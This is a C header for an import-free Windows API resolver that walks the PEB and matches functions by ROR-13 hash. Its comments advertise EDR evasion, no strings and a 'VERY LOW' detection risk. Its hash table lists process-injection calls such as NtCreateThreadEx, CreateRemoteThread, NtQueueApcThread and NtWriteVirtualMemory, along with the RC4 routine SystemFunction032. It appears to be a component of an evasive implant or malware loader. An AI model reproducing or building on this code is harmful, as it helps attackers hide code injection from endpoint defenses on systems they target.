/**
 * PEB Resolver — Import-free API Resolution via PEB Walk
 *
 * Resolves Windows API functions by hash (ROR-13) instead of name strings.
 * Walks PEB -> Ldr -> InMemoryOrderModuleList -> IMAGE_EXPORT_DIRECTORY.
 *
 * Zero imports, zero strings, zero GetProcAddress calls.
 * EDR hooks on GetProcAddress/LdrGetProcedureAddress become useless.
 *
 * Detection Risk: VERY LOW
 *   - No string literals in binary (hashes only)
 *   - No import table entries for resolved APIs
 *   - Read-only memory walk (no writes, no allocations)
 *   - No ETW telemetry generated
 */

#ifndef PEB_RESOLVER_H
#define PEB_RESOLVER_H

#ifdef _WIN32

#include <windows.h>

#ifdef __cplusplus
extern "C" {
#endif

/* =========================================================================
 * Core API
 * ========================================================================= */

/**
 * Resolve any API by DLL name hash + function name hash.
 * Returns function pointer or NULL if not found.
 *
 * @param dll_hash   ROR-13 hash of DLL name (case-insensitive, Unicode)
 * @param func_hash  ROR-13 hash of function name (case-sensitive, ASCII)
 */
void* peb_resolve_api(unsigned int dll_hash, unsigned int func_hash);

/**
 * Resolve from ntdll.dll by function hash only.
 * Convenience wrapper — uses pre-computed ntdll hash.
 */
void* peb_resolve_ntdll(unsigned int func_hash);

/**
 * Resolve from kernel32.dll by function hash only.
 * Convenience wrapper — uses pre-computed kernel32 hash.
 */
void* peb_resolve_kernel32(unsigned int func_hash);

/**
 * Resolve from any DLL by hash. Walks all loaded modules.
 * Returns first match across all DLLs.
 */
void* peb_resolve_any(unsigned int func_hash);

/**
 * Compute ROR-13 hash of an ASCII string at runtime.
 * Use for dynamic resolution when hash isn't known at build time.
 */
unsigned int peb_hash_ascii(const char* str);

/**
 * Compute ROR-13 hash of a Unicode (wide) string at runtime.
 * Automatically lowercases for case-insensitive DLL matching.
 */
unsigned int peb_hash_unicode(const wchar_t* str);

/**
 * Init / status. init() caches ntdll + kernel32 base addresses.
 */
int  peb_resolver_init(void);
int  peb_resolver_is_ready(void);

/* =========================================================================
 * Pre-computed Hashes (ROR-13, build-time constants)
 *
 * Generate with: peb_hash_ascii("FunctionName")
 *            or: peb_hash_unicode(L"kernel32.dll")
 * ========================================================================= */

/* DLL name hashes (Unicode, case-insensitive ROR-13) */
#define H_NTDLL                         0x3CFA685Du
#define H_KERNEL32                      0x6A4ABC5Bu
#define H_KERNELBASE                    0x03F87B59u
#define H_ADVAPI32                      0x334A7854u
#define H_USER32                        0x63C84283u
#define H_MSVCRT                        0x7C8B22E3u

/* ntdll.dll function hashes (ASCII ROR-13) */
#define H_NtAllocateVirtualMemory       0xF783B8ECu
#define H_NtProtectVirtualMemory        0x50E92888u
#define H_NtFreeVirtualMemory           0x2802C609u
#define H_NtWriteVirtualMemory          0xC3170192u
#define H_NtReadVirtualMemory           0xA4CFA21Cu
#define H_NtCreateThreadEx              0x64DC7453u
#define H_NtClose                       0x40D6E69Du
#define H_NtQueryInformationProcess     0x8CDFDB18u
#define H_NtOpenProcess                 0x4B82F718u
#define H_NtDelayExecution              0xF5A6C4C2u
#define H_NtWaitForSingleObject         0xE8AC1B63u
#define H_NtQueueApcThread              0x0A6664B8u
#define H_NtSetContextThread            0xFB233FCBu
#define H_NtGetContextThread            0xEBB0A804u
#define H_NtResumeThread                0x5A4DA73Cu
#define H_NtSuspendThread               0xE043A4E2u
#define H_NtSignalAndWaitForSingleObject 0x38A3C098u
#define H_RtlInitUnicodeString          0xEF52B589u
#define H_LdrLoadDll                    0x9E456A43u

/* kernel32.dll function hashes (ASCII ROR-13) */
#define H_VirtualAlloc                  0x4C0DACC9u
#define H_VirtualFree                   0x30633ACDu
#define H_VirtualProtect                0xC38AE110u
#define H_CreateRemoteThread            0x72BD9CDDu
#define H_WriteProcessMemory            0xD83D6AA1u
#define H_ReadProcessMemory             0x489AAB52u
#define H_LoadLibraryA                  0x726774C0u
#define H_GetProcAddress                0x7C0DFCAA  /* ironic — for fallback */
#define H_CloseHandle                   0x528796C6u
#define H_CreateFileA                   0x4FDAF6D8u
#define H_GetModuleHandleA              0xD3324904u
#define H_OpenProcess                   0xEFE131C0u
#define H_CreateEventA                  0x0BE057EEu
#define H_SetEvent                      0x68C0C920u
#define H_WaitForSingleObject           0xDF1B3DA7u
#define H_Sleep                         0xDB2D49B0u
#define H_GetCurrentProcess             0x51AE2B6Cu
#define H_GetCurrentThread              0x07B3A2D4u
#define H_GetTickCount64                0xDDD84B3Cu

/* advapi32.dll function hashes */
#define H_SystemFunction032             0xE58C8805u

#ifdef __cplusplus
}
#endif

#endif /* _WIN32 */
#endif /* PEB_RESOLVER_H */
